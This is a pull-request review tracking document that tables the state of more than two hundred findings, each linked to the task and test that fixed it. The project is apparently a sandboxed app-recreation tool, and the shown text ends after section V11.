# Final state of the review findings of pull request 516

Base of this table: `fleet/recreate` at 918804d1, which holds T-90 (F16) and
T-88 (F15).

`00-index.md` lists 186 finding IDs, with R13. It has no ID under R04, R05 and
R11. This table also has their 52 IDs, from the reviews and the fix tables.

First review (R01 to R13), after the second fix round:

| State | Count |
| --- | --- |
| fixed | 234 |
| not a defect | 1 |
| open | 3 |
| total | 238 |

The 3 open findings: R12-F3 (owner G14, plain-mode draft approval in O), R12-F9
and R12-F10 (operator decision). Later state: G14 fixed R12-F3 (`fix-V14.md`).
R12-F9 and R12-F10 are known limits (section "Known limits").

Second review (V01 to V13, 152 IDs), from the tables `fix-V00.md` (unit V03)
to `fix-V12.md`:

| State | Count |
| --- | --- |
| fixed | 151 |
| fixed, 1 part open | 1 (V13-F12: the lineage id is an operator decision) |
| total | 152 |

Task of each second-round fix table: T-108 (V00, unit V03), T-109 (V01), T-110
(V02), T-111 (V04), T-112 (V05), T-113 (V06), T-114 (V07), T-115 (V08), T-116
(V09), T-117 (V10), T-118 (V11, landed with T-117), T-119 (V12). V13 has no own
table: each V13 row is in the tables of the units that it names.

Task of each fix table: T-58 (F00), T-59 (R01), T-60 (R02), T-61 (R03), T-62
(R04), T-63 (R05), T-64 (R06), T-65 (R07), T-66 (R08), T-67 (R09), T-68 (R10),
T-69 (R11), T-70 (R12), T-86 (F13), T-87 (F14).

## R01

| ID | State | Task, test or reason |
| --- | --- | --- |
| R01-F1 | fixed | T-59 `test_git_checkout_runs_no_filter_of_the_operator_config` |
| R01-F2 | fixed | T-59 `test_git_admits_tree_entries_before_any_blob_is_written` |
| R01-F3 | fixed | T-59 `test_tar_extended_metadata_counts_against_the_total_cap` |
| R01-F4 | fixed | T-59 `test_generated_code_is_fingerprinted_and_omissions_are_recorded`; the refusal at the wall is T-66 `test_incomplete_fingerprint_coverage_is_refused` |
| R01-F5 | fixed | T-58, T-59 `test_a_curation_after_triage_makes_gate1_refuse_the_packet` |
| R01-F6 | fixed | T-59 `test_static_behaviors_carry_the_unauthored_rules_unknown` |
| R01-F7 | fixed | T-59 `test_a_compound_declaration_takes_the_class_of_its_operators` |
| R01-F8 | fixed | T-59 `test_fingerprint_memory_is_bounded_and_the_bound_is_reported` (bounded, no on-disk index) |
| R01-F9 | fixed | T-59 `test_a_linked_side_folder_of_the_base_is_refused` |
| R01-F10 | fixed | T-59 `test_reserved_ids_are_never_generated`; T-61 `test_a_reserved_capability_id_is_refused_before_approval` |
| R01-F11 | fixed | T-59 `test_reserved_ids_are_never_generated` |
| R01-F12 | fixed | T-59 `test_ids_do_not_change_when_an_unrelated_folder_appears` |
| R01-F13 | fixed | T-59 `test_python_and_cargo_entries_resolve_to_their_files` |
| R01-F14 | fixed | T-59 `test_a_name_match_is_only_candidate_test_evidence` |
| R01-F15 | fixed | T-59 `test_a_split_moves_the_asset_need_and_keeps_test_evidence` |
| R01-F16 | fixed | T-59 `test_parallel_curations_keep_every_edit` |
| R01-F17 | fixed | T-59 `test_vendored_licences_and_manifests_are_scanned` |
| R01-F18 | fixed | T-59 `test_a_broken_manifest_makes_coverage_partial` |
| R01-F19 | fixed | T-59 `test_a_bad_asset_name_leaves_no_artifact_and_no_source` |
| R01-F20 | fixed | T-59 `test_git_symlink_is_skipped_like_a_local_symlink` |
| R01-F21 | fixed | T-59 `test_growth_after_stat_cannot_pass_the_total_cap` |
| R01-F22 | fixed | T-59 `test_the_harness_never_reads_an_api_key_value` |
| R01-F23 | fixed | T-59 `test_the_summary_counts_each_decision` |
| R01-F24 | fixed | T-59 `test_an_edit_field_of_another_operation_is_refused` |
| R01-F25 | fixed | T-59 `test_a_truncated_image_header_records_no_dimensions` |
| R01-F26 | fixed | T-59 `test_archives_keep_empty_folders_like_a_local_folder` |

## R02

| ID | State | Task, test or reason |
| --- | --- | --- |
| R02-F1 | fixed | T-60 `test_out_selection_is_not_an_option` |
| R02-F2 | fixed | T-60 `test_gate1_packet_shows_the_cycles_of_the_graph` |
| R02-F3 | fixed | T-60 `test_out_selection_is_not_an_option` |
| R02-F4 | fixed | T-60 `test_outside_and_exported_behaviors_that_differ_are_unknown_coverage` |
| R02-F5 | fixed | T-60 `test_a_second_graph_run_keeps_a_declared_cycle_and_its_break` |
| R02-F6 | fixed | T-60 `test_many_import_rows_scan_in_linear_time` |
| R02-F7 | fixed | T-60 `test_deep_rust_use_tree_is_a_scan_limit` |
| R02-F8 | fixed | T-60 `test_graph_refuses_a_task_with_a_gate1_decision`; readers by T-66, T-67, T-68, T-69 |
| R02-F9 | fixed | T-60 `test_inventory_paths_outside_the_quarantine_are_not_read` |
| R02-F10 | fixed | T-60 `test_out_selection_is_not_an_option` |
| R02-F11 | fixed | T-60 `test_quoted_values_keep_their_case_and_spaces` |
| R02-F12 | fixed | T-60 `test_map_to_a_missing_internal_id_is_refused` |
| R02-F13 | fixed | T-60 `test_malformed_json_input_is_refused_with_exit_2` |
| R02-F14 | fixed | T-60 `test_regex_after_a_control_condition_is_not_an_import` |
| R02-F15 | fixed | T-60 `test_javascript_imports_accept_line_breaks_and_need_a_literal` |
| R02-F16 | fixed | T-60 `test_python_raw_string_keeps_an_escaped_delimiter` |
| R02-F17 | fixed | T-60 `test_shell_heredoc_ends_only_at_its_exact_line` |
| R02-F18 | fixed | T-60 `test_php_close_tag_ends_a_line_comment` |
| R02-F19 | fixed | T-60 `test_ruby_percent_string_balances_nested_pairs` |
| R02-F20 | fixed | T-60 `test_from_import_keeps_the_package_module_for_a_name_it_defines` |
| R02-F21 | fixed | T-60 `test_require_of_the_parent_folder_resolves_the_root_index` |
| R02-F22 | fixed | T-60 `test_an_unread_go_mod_gives_no_module_mapping` |
| R02-F23 | fixed | T-60 `test_compare_schema_wants_an_integer_version`; other schemas and `intakelib/schema.py` stay a follow-up outside this pull request |
| R02-F24 | fixed | T-60 `test_c_include_after_a_comment` |

## R03

| ID | State | Task, test or reason |
| --- | --- | --- |
| R03-F1 | fixed | T-61 `test_a_stop_in_the_operator_root_outranks_the_task_manifest` |
| R03-F2 | fixed | T-61 `test_a_packet_older_than_the_audit_log_is_refused` |
| R03-F3 | fixed | T-58, T-61 `test_a_capability_edit_that_keeps_every_id_is_refused` |
| R03-F4 | fixed | T-61 `test_a_stop_that_commits_first_wins_over_a_later_approval` |
| R03-F5 | fixed | T-61 `test_destination_inside_another_checkout_is_refused` |
| R03-F6 | fixed | T-61 `test_a_reserved_capability_id_is_refused_before_approval` |
| R03-F7 | fixed | T-61 `test_independent_statements_on_1_line_are_not_a_proven_flow` |
| R03-F8 | fixed | T-61 `test_empty_submodule_folder_is_a_coverage_gap` |
| R03-F9 | fixed | T-61 `test_a_pipe_as_the_audit_log_is_refused_at_once` |
| R03-F10 | fixed | T-61 `test_container_values_get_the_line_diagnostic` |
| R03-F11 | fixed | T-61 `test_many_distinct_keys_are_checked_in_linear_time` |
| R03-F12 | fixed | T-61 `test_an_audit_only_malicious_abort_counts_the_auditor` |
| R03-F13 | fixed | T-61 `test_identifier_values_with_a_final_newline_are_refused` |

## R04

| ID | State | Task, test or reason |
| --- | --- | --- |
| R04-F1 | fixed | T-62 `test_the_app_cannot_replace_the_logs_that_the_supervisor_reads` |
| R04-F2 | fixed | T-62 `test_reads_outside_the_allowlist_and_outside_writes_are_denied` |
| R04-F3 | fixed | T-62 `test_a_capture_failure_still_tears_down_and_reaps_the_child` |
| R04-F4 | fixed | T-62 `test_a_daemon_with_a_scrubbed_environment_is_swept` |
| R04-F5 | fixed | T-62 `test_cleanup_signals_no_process_outside_the_sandbox_that_carries_the_run_tag` |
| R04-F6 | fixed | T-62 `test_network_is_denied_and_loopback_opens_only_the_declared_port` |
| R04-F7 | fixed | T-62 `test_declared_secret_in_independent_spellings` |
| R04-F8 | fixed | T-62 `test_redaction_work_is_bounded` |
| R04-F9 | fixed | T-62 `test_a_profile_that_the_sandbox_rejects_is_a_refusal_and_runs_nothing` |
| R04-F10 | fixed | T-62 `test_a_declared_secret_in_argv_is_redacted_in_the_record_and_the_response` |
| R04-F11 | fixed | T-62 `test_bad_plans_are_refused` |
| R04-F12 | fixed | T-62 `test_strict_json_refuses_a_nonfinite_number_and_auto_reads_it_as_text` |
| R04-F13 | fixed | T-62 `test_suppression_publishes_no_payload_that_holds_a_declared_value` |
| R04-F14 | fixed | T-62 `test_a_bwrap_host_refuses_a_loopback_port` |
| R04-F15 | fixed | T-62 `test_two_keys_that_redact_to_one_marker_keep_both_entries` |

## R05

| ID | State | Task, test or reason |
| --- | --- | --- |
| R05-F1 | fixed | T-63 `test_horch_starts_only_the_installed_chrome` |
| R05-F2 | fixed | T-63 `test_document_requests_are_held_until_the_client_allows_them` |
| R05-F3 | fixed | T-63 `test_stop_never_signals_a_process_that_is_not_the_recorded_chrome` |
| R05-F4 | fixed | T-63 `test_a_blocked_write_stops_at_the_command_deadline` |
| R05-F5 | fixed | T-63 `test_a_same_document_navigation_needs_no_load_event` |
| R05-F6 | fixed | T-63 `test_the_event_queue_has_a_byte_budget` |
| R05-F7 | fixed | T-63 `test_empty_continuation_frames_cannot_grow_a_message_without_bound` |
| R05-F8 | fixed | T-63 `test_the_tab_refuses_methods_that_give_a_user_gesture_or_change_interception` |
| R05-F9 | fixed | T-63 `test_a_live_lock_holder_is_never_expired` |
| R05-F10 | fixed | T-63 `test_startup_retries_a_chrome_that_exits_at_once` |
| R05-F11 | fixed | T-63 `test_a_bad_timeout_is_a_usage_error_for_each_action` |
| R05-F12 | fixed | T-63 `test_diagnostics_never_echo_url_credentials` |
| R05-F13 | fixed | T-63 `test_a_reply_needs_exactly_one_valid_result_or_error` |
| R05-F14 | fixed | T-63 `test_http_lengths_and_header_sizes_fail_as_cdp_errors` |
| R05-F15 | fixed | T-63 `test_equivalent_ipv6_spellings_are_one_origin` |
| R05-F16 | fixed | T-63 `test_nonminimal_lengths_and_bad_close_frames_are_protocol_errors` |
| R05-F17 | not a defect | No caller reads `/json/list`. T-88 removed it from the spec. |
| R05-F18 | fixed | T-63 `test_the_require_flag_survives_the_environment_isolation` |

## R06

| ID | State | Task, test or reason |
| --- | --- | --- |
| R06-F1 | fixed | T-64 `test_a_redirect_out_of_the_allowlist_ends_the_admitted_transaction` |
| R06-F2 | fixed | T-64 `test_a_page_load_outside_the_allowlist_is_blocked_before_it_is_sent` |
| R06-F3 | fixed | T-64 `test_a_declared_secret_across_a_text_cut_is_redacted` |
| R06-F4 | fixed | T-64 `test_the_capture_budget_omits_rows_and_reports_them` |
| R06-F5 | fixed | T-64 `test_unreferenced_maps_are_not_read` |
| R06-F6 | fixed | T-64 `test_a_failed_dom_snapshot_fails_the_step_and_storage_is_still_recorded` |
| R06-F7 | fixed | T-90 `test_web_unit_with_a_scenario_that_the_replay_does_not_check_in_full_does_not_pass` |
| R06-F8 | fixed | T-64 `test_a_post_redirected_to_a_get_keeps_no_post_body` |
| R06-F9 | fixed | T-64 `test_events_during_the_final_screenshot_are_collected` |
| R06-F10 | fixed | T-64 `test_loading_and_body_failures_are_recorded_apart_from_success`; T-65 `test_an_exchange_that_did_not_complete_is_excluded` |
| R06-F11 | fixed | T-64 `test_a_map_the_page_did_not_request_is_a_coverage_unknown` |
| R06-F12 | fixed | T-64 `test_an_ipv6_origin_keeps_its_brackets` |
| R06-F13 | fixed | T-64 `test_invalid_scenarios_are_refused_before_chrome` |
| R06-F14 | fixed | T-64 `test_a_path_replaced_after_the_walk_is_not_followed` |
| R06-F15 | fixed | T-64 `test_decoder_limits_apply_before_large_allocations` |
| R06-F16 | fixed | T-64 `test_root_relative_and_protocol_relative_sources_resolve_by_url` |
| R06-F17 | fixed | T-64 `test_concurrent_redirects_to_one_target_keep_every_transaction` |
| R06-F18 | fixed | T-64 `test_same_document_routes_are_reached` |
| R06-F19 | fixed | T-64 `test_a_url_less_script_is_attributed_to_its_context_origin` |
| R06-F20 | fixed | T-64 `test_a_document_change_during_the_snapshot_fails_the_step` |
| R06-F21 | fixed | T-64 `test_recorder_omissions_survive_the_transport_counter` |
| R06-F22 | fixed | T-64 `test_an_empty_input_value_and_an_empty_storage_value_are_valid` |
| R06-F23 | fixed | T-64 `test_a_bad_timeout_is_a_caller_mistake_before_chrome` |
| R06-F24 | fixed | T-64 `test_contradictory_records_are_refused_at_the_write`; T-65 `test_contradictory_step_and_screenshot_records_are_refused` |

## R07

| ID | State | Task, test or reason |
| --- | --- | --- |
| R07-F1 | fixed | T-65 `test_a_private_identifier_in_a_key_needs_a_handed_off_public_name` |
| R07-F2 | fixed | T-65 `test_script_html_and_source_map_bodies_never_enter_the_bundle` |
| R07-F3 | fixed | T-65 `test_a_credential_field_of_a_json_body_is_a_finding` |
| R07-F4 | fixed | T-65 `test_a_scenario_with_no_step_is_incomplete` |
| R07-F5 | fixed | T-65 `test_an_item_only_history_starts_from_the_first_read` |
| R07-F6 | fixed | T-65 `test_a_queried_list_replays_its_recorded_responses` |
| R07-F7 | fixed | T-65 `test_put_and_patch_keep_their_own_status` |
| R07-F8 | fixed | T-65 `test_a_create_that_returns_an_existing_item_is_not_a_create` |
| R07-F9 | fixed | T-65 `test_a_change_of_list_shape_keeps_the_resource_static` |
| R07-F10 | fixed | T-65 `test_build_refuses_a_bundle_larger_than_the_reader_limit` |
| R07-F11 | fixed | T-65 `test_the_test_command_runs_in_seatbelt_with_a_scrubbed_environment` |
| R07-F12 | fixed | T-65 `test_redirects_are_reported_as_unmodeled` |
| R07-F13 | fixed | T-65 `test_serve_refuses_a_stateful_route_that_cannot_answer` |
| R07-F14 | fixed | T-65 `test_a_failed_build_removes_the_earlier_draft` |
| R07-F15 | fixed | T-65 `test_json_comparison_keeps_the_type` |
| R07-F16 | fixed | T-65 `test_a_named_reset_never_takes_a_response_of_another_scenario` |
| R07-F17 | fixed | T-65 `test_the_control_namespace_is_reserved` |

## R08

| ID | State | Task, test or reason |
| --- | --- | --- |
| R08-F1 | fixed | T-66 `test_quarantine_folder_link_into_k_is_not_followed` |
| R08-F2 | fixed | T-66 `test_draft_changed_after_the_sanitizer_is_rejected` |
| R08-F3 | fixed | T-66 `test_stale_packet_approval_is_refused` |
| R08-F4 | fixed | T-66 `test_public_contract_names_do_not_exempt_parts_or_provenance` |
| R08-F5 | fixed | T-66 `test_payload_and_scenario_leaks_are_blocked_and_quarantined` |
| R08-F6 | fixed | T-66 `test_prose_leaks_are_blocked_and_quarantined` |
| R08-F7 | fixed | T-58, T-66 `test_contract_refuses_a_spec_and_package_changed_together` |
| R08-F8 | fixed | T-66 `test_context_rejection_publishes_nothing` |
| R08-F9 | fixed | T-66 `test_spec_too_large_after_formatting_is_not_published` |
| R08-F10 | fixed | T-66 `test_unsupported_json_is_rejected_in_a_mixed_batch` |
| R08-F11 | fixed | T-66 `test_unit_metadata_must_match_the_plan` |
| R08-F12 | fixed | T-66 `test_coverage_ids_must_be_unique_and_resolved` |
| R08-F13 | fixed | T-66 `test_contract_record_names_the_handoff_generation` |
| R08-F14 | fixed | T-66 `test_contract_refusals` |
| R08-F15 | fixed | T-66 `test_generic_json_keys_are_scanned` |
| R08-F16 | fixed | T-66 `test_prose_leaks_are_blocked_and_quarantined` |

## R09

| ID | State | Task, test or reason |
| --- | --- | --- |
| R09-F1 | fixed | T-67 `test_a_clean_role_that_changes_controller_evidence_halts_the_task` |
| R09-F2 | fixed | T-67 `test_an_unlisted_change_in_the_own_set_during_a_sibling_is_an_incident` |
| R09-F3 | fixed | T-67 `test_a_reviewer_that_writes_no_new_review_does_not_settle` |
| R09-F4 | fixed | T-67 `test_a_new_handoff_of_the_spec_makes_the_record_stale` |
| R09-F5 | fixed | T-67 `test_a_dependent_starts_only_after_its_upstream_passed_gate2` |
| R09-F6 | fixed | T-67 `test_a_halted_task_refuses_every_role_admission` |
| R09-F7 | fixed | T-67 `test_no_approval_step_while_an_auditor_runs` |
| R09-F8 | fixed | T-67 `test_a_snapshot_over_1_mb_settles` |
| R09-F9 | fixed | T-67 `test_a_unit_incident_is_final_and_the_report_follows`; T-68 `test_report_shows_a_unit_incident_that_gate2_did_not_verify` |
| R09-F10 | fixed | T-67 `test_a_revised_plan_of_a_later_attempt_is_offered_again` |
| R09-F11 | fixed | T-67 `test_a_parent_segment_in_a_changed_file_is_refused` |
| R09-F12 | fixed | T-67 `test_a_symlinked_drafts_root_is_not_read` |
| R09-F13 | fixed | T-67 `test_spawn_failure_ends_the_claim_and_frees_it` |
| R09-F14 | fixed | T-67 `test_the_audit_digest_has_the_triage_budget` |
| R09-F15 | fixed | T-67 `test_a_state_path_with_a_space_gets_clean_briefs_and_quoted_commands` |

## R10

| ID | State | Task, test or reason |
| --- | --- | --- |
| R10-F1 | fixed | T-68 `test_sandbox_denies_reads_of_a_local_checkout_outside_the_state_base` |
| R10-F2 | fixed | T-68 `test_unit_incident_fails_the_unit` |
| R10-F3 | fixed | T-68 `test_review_without_scenario_results_sends_the_unit_back` |
| R10-F4 | fixed | T-68 `test_tests_run_on_the_bytes_that_gate2_records` |
| R10-F5 | fixed | T-68 `test_oversized_outside_file_leaves_the_copied_text_check_unverified` |
| R10-F6 | fixed | T-68 `test_scaffold_copy_spends_no_fix_round_of_another_unit` |
| R10-F7 | fixed | T-68 `test_bwrap_run_serves_the_stand_in_inside_its_network_namespace` (no bwrap host ran it) |
| R10-F8 | fixed | T-68 `test_symlinked_out_folder_is_refused` |
| R10-F9 | fixed | T-68 `test_copied_check_never_changes_the_fix_list_of_gate2` |
| R10-F10 | fixed | T-68 `test_repeated_verify_of_the_same_files_spends_no_fix_round` |
| R10-F11 | fixed | T-68 `test_test_output_is_capped` |
| R10-F12 | fixed | T-68 `test_malformed_handoff_spec_fails_only_its_unit` |
| R10-F13 | fixed | T-68 `test_negative_values_do_not_match_their_positive_values` |
| R10-F14 | fixed | T-68 `test_report_lists_every_outcome_and_no_source_text` |
| R10-F15 | fixed | T-68 `test_report_waits_for_the_task_lock` |
| R10-F16 | fixed | T-68 `test_unreadable_record_is_an_error_that_keeps_its_fix_count` |
| R10-F17 | fixed | T-68 `test_capability_handed_off_under_another_unit_id_fails` |
| R10-F18 | fixed | T-68 `test_fix_paths_refuse_dot_segments_at_every_depth` |

## R11

| ID | State | Task, test or reason |
| --- | --- | --- |
| R11-F1 | fixed | T-69 `test_non_writable_destination_stages_in_k_and_prints_the_command` |
| R11-F2 | fixed | T-69 `test_tracked_symlink_on_an_output_folder_refuses` |
| R11-F3 | fixed | T-69 `test_removal_of_a_name_with_glob_characters_is_literal` |
| R11-F4 | fixed | T-69 `test_ignored_verified_file_is_committed` |
| R11-F5 | fixed | T-69 `test_destination_hooks_do_not_run` |
| R11-F6 | fixed | T-69 `test_export_refuses_while_another_export_holds_the_destination` |
| R11-F7 | fixed | T-69 `test_shared_file_records_every_owner` |
| R11-F8 | fixed | T-69 `test_record_of_another_task_refuses` |
| R11-F9 | fixed | T-69 `test_initialized_repo_with_staged_work_refuses` |
| R11-F10 | fixed | T-69 `test_write_failure_restores_the_destination` |
| R11-F11 | fixed | T-69 `test_file_and_folder_on_1_path_refuse_before_any_write` |
| R11-F12 | fixed | T-69 `test_third_party_licence_file_refuses` |
| R11-F13 | fixed | T-69 `test_unit_with_only_scaffold_rows_retires_its_files` |
| R11-F14 | fixed | T-69 `test_retry_of_an_incremental_export_is_a_no_op` |
| R11-F15 | fixed | T-69 `test_third_party_licence_file_refuses` |
| R11-F16 | fixed | T-69 `test_rules_cover_the_package_of_the_cli` |
| R11-F17 | fixed | T-69 `test_executable_file_keeps_its_mode` (the GATE 2 record holds no mode) |
| R11-F18 | fixed | T-69 `test_oversized_file_refuses_without_a_full_read` |
| R11-F19 | fixed | T-69 `test_unreadable_folder_in_a_unit_refuses` |

## R12

| ID | State | Task, test or reason |
| --- | --- | --- |
| R12-F1 | fixed | T-58 `test_a_decision_written_in_c_does_not_approve_gate1` |
| R12-F2 | fixed | T-58 `test_a_changed_handed_off_spec_is_refused_by_contract` |
| R12-F3 | open | Owner G14. Fleet mode: T-66 `test_draft_changed_after_the_sanitizer_is_rejected`. Plain mode has no approval of the current draft bytes (V12). |
| R12-F4 | fixed | Same as R07-F1 and R08-F4: T-65 `test_a_private_identifier_in_a_key_needs_a_handed_off_public_name` |
| R12-F5 | fixed | Same as R13-F12: T-61 `test_a_packet_older_than_the_audit_log_is_refused` |
| R12-F6 | fixed | Same as R05-F2: T-63 `test_document_requests_are_held_until_the_client_allows_them` |
| R12-F7 | fixed | T-59 `test_a_web_origin_starts_a_task_with_no_source`; T-64 origin check |
| R12-F8 | fixed | T-65 `test_only_standin_publish_writes_the_clean_standin_path` |
| R12-F9 | open | Owner: operator. `recreate` needs a broker so that the sandbox can close the quarantine to the controller. |
| R12-F10 | open | Owner: none. `spawn_only_check` in `crates/horch/src/cmd/spawn.rs` returns early for a caller with an empty `spawn_only`. |
| R12-F11 | fixed | T-70 `the_writer_playbook_gives_the_scaffold_job_the_paths_of_its_brief` |
| R12-F12 | fixed | T-70 `each_shared_role_follows_the_role_file_that_its_brief_names` |
| R12-F13 | fixed | T-92. `cdp.find_chrome` accepts only a file with the name `Google Chrome`, `google-chrome` or `google-chrome-stable`, after it resolves symbolic links (`test_cdp_client.py`). |
| R12-F14 | fixed | T-66, T-68 `test_http_seam_with_replay_none_needs_no_stand_in` |
| R12-F15 | fixed | T-70, text only, no test |
| R12-F16 | fixed | T-66 `test_next_scans_a_draft_before_the_sanitizer` |

## R13

| ID | State | Task, test or reason |
| --- | --- | --- |
| R13-F1 | fixed | T-58 `test_a_role_write_to_a_gate_record_is_a_task_incident` |
| R13-F2 | fixed | T-58 `test_a_changed_handed_off_spec_is_refused_by_contract` |
| R13-F3 | fixed | T-64 `test_a_stored_capture_adds_its_scripts_and_map_paths_to_the_fingerprints`; T-65 and T-66 |
| R13-F4 | fixed | T-67, T-68 `test_report_shows_a_unit_that_failed_its_reviews` |
| R13-F5 | fixed | T-61 `test_a_build_capability_that_depends_on_one_not_built_is_refused`; T-68 `test_graph_of_another_capability_list_is_refused` |
| R13-F6 | fixed | T-69 `test_export_builds_and_tests_the_delivered_tree` (GATE 2 still runs a unit test without its upstream units) |
| R13-F7 | fixed | T-68 `test_scaffold_copy_spends_no_fix_round_of_another_unit` |
| R13-F8 | fixed | T-68 `test_copied_check_never_changes_the_fix_list_of_gate2` |
| R13-F9 | fixed | T-60 `test_gate1_packet_shows_the_cycles_of_the_graph` |
| R13-F10 | fixed | T-60 `test_out_selection_is_not_an_option` |
| R13-F11 | fixed | T-66 `test_stale_packet_approval_is_refused` |
| R13-F12 | fixed | T-61 `test_a_packet_older_than_the_audit_log_is_refused` |
| R13-F13 | fixed | T-62 `test_the_app_cannot_replace_the_logs_that_the_supervisor_reads` |
| R13-F14 | fixed | T-92. `next` lists the observer spawn, the web capture, the stand-in build, sanitizer and publish rows, and the compare row (`test_next_verify_audit.py`). |
| R13-F15 | fixed | T-86 `test_no_d_or_k_file_brief_package_or_export_holds_a_capability_id` |
| R13-F16 | fixed | T-70 `the_app_recreator_sends_a_clean_role_only_its_brief` |
| R13-F17 | fixed | T-67 `test_a_dependent_starts_only_after_its_upstream_passed_gate2` |

# Second review (V01 to V13)

Each row names the fix tables that hold its tests or its reason. A finding with
a part in more than 1 unit has a row in each of those tables.

## V01

| ID | State | Fix tables |
| --- | --- | --- |
| V01-F1 | fixed | fix-V00, fix-V01, fix-V02, fix-V09 |
| V01-F2 | fixed | fix-V00, fix-V01, fix-V02 |
| V01-F3 | fixed | fix-V00, fix-V01, fix-V09 |
| V01-F4 | fixed | fix-V01, fix-V06 |
| V01-F5 | fixed | fix-V01 |
| V01-F6 | fixed | fix-V01 |
| V01-F7 | fixed | fix-V01 |
| V01-F8 | fixed | fix-V01 |
| V01-F9 | fixed | fix-V00, fix-V01 |
| V01-F10 | fixed | fix-V01 |
| V01-F11 | fixed | fix-V01 |

## V02

| ID | State | Fix tables |
| --- | --- | --- |
| V02-F1 | fixed | fix-V00, fix-V02 |
| V02-F2 | fixed | fix-V01, fix-V02, fix-V09, fix-V11 |
| V02-F3 | fixed | fix-V02 |
| V02-F4 | fixed | fix-V02 |
| V02-F5 | fixed | fix-V02, fix-V12 |
| V02-F6 | fixed | fix-V02 |
| V02-F7 | fixed | fix-V02 |
| V02-F8 | fixed | fix-V02 |
| V02-F9 | fixed | fix-V02 |
| V02-F10 | fixed | fix-V02 |
| V02-F11 | fixed | fix-V02, fix-V12 (the other 17 schemas) |

## V03

| ID | State | Fix tables |
| --- | --- | --- |
| V03-F1 | fixed | fix-V00 |
| V03-F2 | fixed | fix-V00, fix-V01, fix-V02, fix-V08, fix-V09 |
| V03-F3 | fixed | fix-V00 |
| V03-F4 | fixed | fix-V00 |
| V03-F5 | fixed | fix-V00, fix-V01 |
| V03-F6 | fixed | fix-V00, fix-V09 |
| V03-F7 | fixed | fix-V00, fix-V01 |
| V03-F8 | fixed | fix-V00 |

## V04

| ID | State | Fix tables |
| --- | --- | --- |
| V04-F1 | fixed | fix-V04, fix-V12 |
| V04-F2 | fixed | fix-V04, fix-V10 |
| V04-F3 | fixed | fix-V04, fix-V09 |
| V04-F4 | fixed | fix-V04 |
| V04-F5 | fixed | fix-V04 |
| V04-F6 | fixed | fix-V04 |
| V04-F7 | fixed | fix-V04 |
| V04-F8 | fixed | fix-V04 |
| V04-F9 | fixed | fix-V04 |

## V05

| ID | State | Fix tables |
| --- | --- | --- |
| V05-F1 | fixed | fix-V05 |
| V05-F2 | fixed | fix-V05 |
| V05-F3 | fixed | fix-V05 |
| V05-F4 | fixed | fix-V05 |
| V05-F5 | fixed | fix-V05 |
| V05-F6 | fixed | fix-V05 |
| V05-F7 | fixed | fix-V05, fix-V06 |
| V05-F8 | fixed | fix-V05 |
| V05-F9 | fixed | fix-V05 |
| V05-F10 | fixed | fix-V05 |
| V05-F11 | fixed | fix-V05 |
| V05-F12 | fixed | fix-V05 |
| V05-F13 | fixed | fix-V05 |
| V05-F14 | fixed | fix-V05 |

## V06

| ID | State | Fix tables |
| --- | --- | --- |
| V06-F1 | fixed | fix-V00, fix-V06 |
| V06-F2 | fixed | fix-V06, fix-V08 |
| V06-F3 | fixed | fix-V06, fix-V07 |
| V06-F4 | fixed | fix-V06 |
| V06-F5 | fixed | fix-V06, fix-V07 |
| V06-F6 | fixed | fix-V05, fix-V06 |
| V06-F7 | fixed | fix-V06 |
| V06-F8 | fixed | fix-V06 |
| V06-F9 | fixed | fix-V06 |
| V06-F10 | fixed | fix-V06 |
| V06-F11 | fixed | fix-V05, fix-V06 |
| V06-F12 | fixed | fix-V05, fix-V06 |
| V06-F13 | fixed | fix-V06, fix-V07 |

## V07

| ID | State | Fix tables |
| --- | --- | --- |
| V07-F1 | fixed | fix-V07, fix-V09 |
| V07-F2 | fixed | fix-V07 |
| V07-F3 | fixed | fix-V07 |
| V07-F4 | fixed | fix-V07 |
| V07-F5 | fixed | fix-V07 |
| V07-F6 | fixed | fix-V07 |
| V07-F7 | fixed | fix-V07, fix-V09, fix-V10 |
| V07-F8 | fixed | fix-V07, fix-V10 |
| V07-F9 | fixed | fix-V07 |
| V07-F10 | fixed | fix-V07 |
| V07-F11 | fixed | fix-V07 |
| V07-F12 | fixed | fix-V07 |
| V07-F13 | fixed | fix-V07 |
| V07-F14 | fixed | fix-V06, fix-V07 |
| V07-F15 | fixed | fix-V07 |
| V07-F16 | fixed | fix-V07 |
| V07-F17 | fixed | fix-V07 |
| V07-F18 | fixed | fix-V07, fix-V10 |

## V08

| ID | State | Fix tables |
| --- | --- | --- |
| V08-F1 | fixed | fix-V00, fix-V08, fix-V09 |
| V08-F2 | fixed | fix-V00, fix-V08, fix-V09 |
| V08-F3 | fixed | fix-V08, fix-V09 |
| V08-F4 | fixed | fix-V08, fix-V09 |
| V08-F5 | fixed | fix-V08, fix-V09 |
| V08-F6 | fixed | fix-V01, fix-V08 |
| V08-F7 | fixed | fix-V08 |
| V08-F8 | fixed | fix-V08, fix-V10 |
| V08-F9 | fixed | fix-V00, fix-V08 |
| V08-F10 | fixed | fix-V08 |

## V09

| ID | State | Fix tables |
| --- | --- | --- |
| V09-F1 | fixed | fix-V09, fix-V10 |
| V09-F2 | fixed | fix-V00, fix-V07, fix-V08, fix-V09 |
| V09-F3 | fixed | fix-V09 |
| V09-F4 | fixed | fix-V09, fix-V10 |
| V09-F5 | fixed | fix-V09, fix-V10 |
| V09-F6 | fixed | fix-V00, fix-V09, fix-V12 |
| V09-F7 | fixed | fix-V04, fix-V09 |
| V09-F8 | fixed | fix-V09 |
| V09-F9 | fixed | fix-V08, fix-V09 |
| V09-F10 | fixed | fix-V09 |

## V10

| ID | State | Fix tables |
| --- | --- | --- |
| V10-F1 | fixed | fix-V09, fix-V10, fix-V12 |
| V10-F2 | fixed | fix-V08, fix-V09, fix-V10 |
| V10-F3 | fixed | fix-V08, fix-V10 |
| V10-F4 | fixed | fix-V09, fix-V10, fix-V11 |
| V10-F5 | fixed | fix-V06, fix-V10, fix-V11 |
| V10-F6 | fixed | fix-V10, fix-V11 |
| V10-F7 | fixed | fix-V10, fix-V11 |
| V10-F8 | fixed | fix-V09, fix-V10 |
| V10-F9 | fixed | fix-V10 |
| V10-F10 | fixed | fix-V10 |

## V11

| ID | State | Fix tables |
| --- | --- | --- |
| V11-F1 | fixed | fix-V11 |
| V11-F2 | fixed | fix-V11 |
| V11-F3 | fixed | fix-V11 |
| V11-F4 | fixed | fix-V11 |
| V11-F5 | fixed | fix-V09, fix-V11 |
| V11-F6 | fixed | fix-V11 |
| V11-F7 | fixed | fix-V11 |
| V11-F8 | fixed | fix-V11 |
| V11-F9 | fixed | fix-V11 |
| V11-F10 | fixed | fix-V11 |
| V11-F11 | fixed | fix-V11 |
| V11-F12 | fixed | fix-V11 |
